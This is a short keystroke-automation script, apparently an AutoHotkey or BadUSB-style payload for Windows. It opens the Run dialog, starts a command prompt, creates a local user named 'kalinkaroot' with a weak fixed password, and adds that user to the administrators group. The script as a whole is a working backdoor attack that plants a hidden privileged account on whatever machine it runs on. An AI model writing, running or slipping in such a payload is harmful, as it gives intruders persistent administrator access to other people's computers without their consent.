Sleep, 1000
Send, #r
Sleep, 300
Send, cmd
Send, {Enter}
Sleep, 500
Send, net user kalinkaroot Password123 /add
Send, {Enter}
Sleep, 300
Send, net localgroup administrators kalinkaroot /add
Send, {Enter}
